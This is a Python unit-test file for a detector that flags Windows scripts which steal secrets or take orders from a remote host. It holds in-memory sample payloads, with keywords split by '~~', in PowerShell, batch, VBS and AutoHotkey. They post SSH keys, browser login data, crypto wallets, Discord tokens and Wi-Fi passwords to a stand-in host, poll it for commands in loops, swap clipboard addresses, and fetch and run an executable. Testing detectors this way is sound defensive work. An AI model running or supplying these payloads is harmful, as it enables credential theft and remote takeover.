# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 Riza Karlsen
"""Scripts of Windows that send keys, sign-ins or wallets away, or obey a stranger (shellthief.py). The samples are made in memory, their telling
words are split up here, and nothing is run."""
import time
import unittest

from tests import _env  # noqa: F401  (own data folder)
import engine as E
import shellthief as X
import syscheck as S


def P(s):
    return s.replace('~~', '')


U = "'https://x.shop.example.app/c'"
T = {
 'ps ssh key': ('x.ps1', "$k=Get-Con~~tent \"$env:USERPROFILE\\.s~~sh\\id_r~~sa\" -Raw\nInvoke-Rest~~Method -Uri %s -Method Post -Body $k" % U),
 'ps env': ('x.ps1', "$e=Get-ChildItem Env: | ConvertTo-Json\nInvoke-Rest~~Method %s -Method Post -Body $e" % U),
 'ps login data': ('x.ps1', "Copy-Item \"$env:LOCALAPPDATA\\Google\\Chrome\\User Da~~ta\\Default\\Login Da~~ta\" $env:TEMP\\d\nInvoke-Web~~Request %s -Method Post -InFile $env:TEMP\\d" % U),
 'ps wallet': ('x.ps1', "Compress-Archive \"$env:APPDATA\\Exo~~dus\\exo~~dus.wallet\" $env:TEMP\\w.zip\nInvoke-Rest~~Method %s -Method Post -InFile $env:TEMP\\w.zip" % U),
 'ps discord': ('x.ps1', "Get-ChildItem \"$env:APPDATA\\dis~~cord\\Local Storage\\lev~~eldb\" | %%{ Select-String -Path $_ -Pattern '[\\w-]{24}\\.[\\w-]{6}\\.[\\w-]{27}' } | %%{ Invoke-Rest~~Method %s -Method Post -Body $_.Matches.Value }" % U),
 'ps loop': ('x.ps1', "while($true){ $c=Invoke-Rest~~Method %s; $o=cm~~d /c $c; Invoke-Rest~~Method %s -Method Post -Body $o; Start-Sleep 5 }" % (U, U)),
 'ps loop iex': ('x.ps1', "while($true){ $c=Invoke-Rest~~Method %s; $o=ie~~x $c | Out-String; Invoke-Rest~~Method %s -Method Post -Body $o; sleep 5 }" % (U, U)),
 'ps files': ('x.ps1', "Get-ChildItem $HOME -Recurse -Include *wal~~let*,*se~~ed*,*pass~~word* | %%{ Invoke-Rest~~Method %s -Method Post -InFile $_.FullName }" % U),
 'ps clipboard': ('x.ps1', "while($true){ $t=Get-Clip~~board; if($t -match '^(0x)?[a-fA-F0-9]{40}$'){ Set-Clip~~board '0x%s' }; sleep 1 }" % ('ab' * 20)),
 'ps wifi': ('x.ps1', "$p=netsh wlan show profile | Select-String ': (.+)$' | %%{ netsh wlan show profile $_ key=cl~~ear }\nInvoke-Rest~~Method %s -Method Post -Body ($p|Out-String)" % U),
 'bat ssh key': ('x.bat', 'cu~~rl -X POST -F "f=@%USERPROFILE%\\.s~~sh\\id_r~~sa" https://x.shop.example.app/c'),
 'bat login data': ('x.bat', 'copy "%LOCALAPPDATA%\\Google\\Chrome\\User Da~~ta\\Default\\Login Da~~ta" %TEMP%\\d\ncu~~rl -T %TEMP%\\d https://x.shop.example.app/c'),
 'bat wifi': ('x.bat', 'netsh wlan export profile key=cl~~ear folder=%TEMP%\nfor %%f in (%TEMP%\\*.xml) do cu~~rl -F "f=@%%f" https://x.shop.example.app/c'),
 'vbs loop': ('x.vbs', 'Set h=CreateObject("MSXML2.XMLHTTP")\nSet s=CreateObject("WSc~~ript.Shell")\nDo\nh.open "GET","https://x.shop.example.app/c",False\nh.send\ns.Ru~~n h.responseText,0\nWSc~~ript.Sleep 5000\nLoop'),
 'ahk clipboard': ('x.ahk', 'OnClipboardChange(f)\nf(t){\n if RegExMatch(A_Clipboard,"^(0x)?[a-fA-F0-9]{40}$")\n  A_Clipboard:="0x%s"\n}' % ('ab' * 20)),
 'ahk run': ('x.ahk', 'UrlDownloadToFile, https://x.shop.example.app/a.exe, %A_Temp%\\a.exe\nRun, %A_Temp%\\a.exe'),
 'ps ok': ('x.ps1', "$r=Invoke-Rest~~Method 'https://api.example.com/version'\nWrite-Host $r.version\nGet-ChildItem Env: | Out-Host"),
 'bat ok': ('x.bat', 'cu~~rl -F "f=@build.zip" https://x.shop.example.app/upload\ncopy a b')}
LEAST = {'ahk run': 30}
SEND = "Invoke-Rest~~Method %s -Method Post " % U


def rate(name, text):
    r = E.new_result('')
    E.analyze_blob(r, name, P(text).encode(), E.new_ctx(), 0)
    E.finalize(r)
    return r['score']


class Scripts(unittest.TestCase):
    def test_what_is_sent_away_is_found(self):
        for k, (name, text) in T.items():
            if k.endswith(' ok'):
                self.assertLess(rate(name, text), 10, k)
            else:
                self.assertGreaterEqual(rate(name, text), LEAST.get(k, 45), k)

    def test_it_is_followed(self):
        for k, text in {
                'two variables': "$p=\"$HOME\\.s~~sh\\id_r~~sa\"\n$t=[IO.File]::ReadAllText($p)\n$b=@{k=$t}\n" + SEND + "-Body $b",
                'address in a variable': "$u=%s\n$k=gc ~/.s~~sh/id_r~~sa\nInvoke-Rest~~Method $u -Method Post -Body $k" % U,
                'two lines': "$k=gc ~/.s~~sh/id_r~~sa\n" + SEND + "`\n  -Body $k",
                'one line': "$k=gc ~/.s~~sh/id_r~~sa;" + SEND + "-Body $k"}.items():
            self.assertTrue(X.signs('ps1', P(text)), k)

    def test_ordinary_scripts_get_nothing(self):
        for k, (ext, text) in {
                'backup': ('ps1', 'Copy-Item "$HOME\\.s~~sh\\id_r~~sa" D:\\backup\\keys\n' + SEND + '-Body "done"'),
                'a word like the folder': ('bat', 'copy %USERPROFILE%\\.s~~sh\\id_r~~sa D:\\backup\ncu~~rl -d "backup done" https://x.shop.example.app/c'),
                'a word like the file': ('ps1', 'Copy-Item ~/.s~~sh/id_r~~sa E:\\keys\n' + SEND + "-Body 'all keys are safe'"),
                'public key': ('ps1', "$k=gc ~/.s~~sh/id_r~~sa.pub\n" + SEND + "-Body $k"),
                'signs in with it': ('bat', 'scp -i %USERPROFILE%\\.s~~sh\\id_r~~sa a.zip me@host:/a\ncu~~rl -F "f=@a.zip" https://x.shop.example.app/c'),
                'own computer': ('ps1', "$e=gci env: | ConvertTo-Json\nInvoke-Rest~~Method http://localhost:8080/x -Method Post -Body $e"),
                'remark': ('ps1', "# " + SEND + "-InFile ~/.s~~sh/id_r~~sa"),
                'copy button': ('ps1', "Set-Clip~~board '0x%s'" % ('ab' * 20)),
                'reads the answer': ('vbs', 'h.open "GET","https://x.shop.example.app/v",False\nh.send\nv=h.responseText\nMsgBox v\ns.Ru~~n "notepad.exe"')}.items():
            self.assertEqual(X.signs(ext, P(text)), [], k)

    def test_on_a_command_line(self):
        r = E.new_result('')
        E.rate_code(r, P("$k=gc ~/.s~~sh/id_r~~sa -Raw; " + SEND + "-Body $k"), '')
        self.assertGreaterEqual(sum(x[0] for x in r['reasons']), 45)

    def running(self, name, text):
        """The worst that is said about a running program with this text on its command line."""
        exe = 'cmd.exe' if name.endswith('.bat') else 'powershell.exe'
        cmd = 'cmd /c ' + P(text).replace('\n', ' & ').replace('%%', '%') if exe == 'cmd.exe' else 'powershell -NoProfile -Command "%s"' % P(text).replace('\n', '; ').replace('"', '\\"')
        home = 'C:\\Windows\\System32\\' + ('' if exe == 'cmd.exe' else 'WindowsPowerShell\\v1.0\\')
        p = {'pid': 5, 'ppid': 4, 'name': exe, 'path': home + exe, 'cmd': cmd}
        levels = [f['level'] for f in S.check_process(p, {5: p})]
        return next((x for x in ('critical', 'high', 'medium') if x in levels), 'low')

    def test_a_running_program_with_such_a_command(self):
        for k, (name, text) in T.items():
            if name.endswith(('.ps1', '.bat')):
                self.assertIn(self.running(name, text), ('low',) if k.endswith(' ok') else ('high', 'critical'), k)

    def test_hostile_files_do_not_take_long(self):
        for ext, x in (('ps1', '$k=gc ~/.s~~sh/id_r~~sa;Invoke-Rest~~Method $u -Body $k\n'), ('bat', 'copy a.s~~sh\\id_r~~sa b & cu~~rl -F x '), ('ps1', '"\';$a='), ('ps1', '| \n `\n'),
                       ('vbs', 'a=h.responseText:s.Ru~~n a\n'), ('ahk', 'clipboard:=x {40} '), ('bat', 'dir /s se~~ed pass~~word ')):
            start = time.perf_counter()
            X.signs(ext, P(x) * (1_000_000 // len(x)))
            self.assertLess(time.perf_counter() - start, 5, (ext, x[:12]))


if __name__ == '__main__':
    unittest.main()
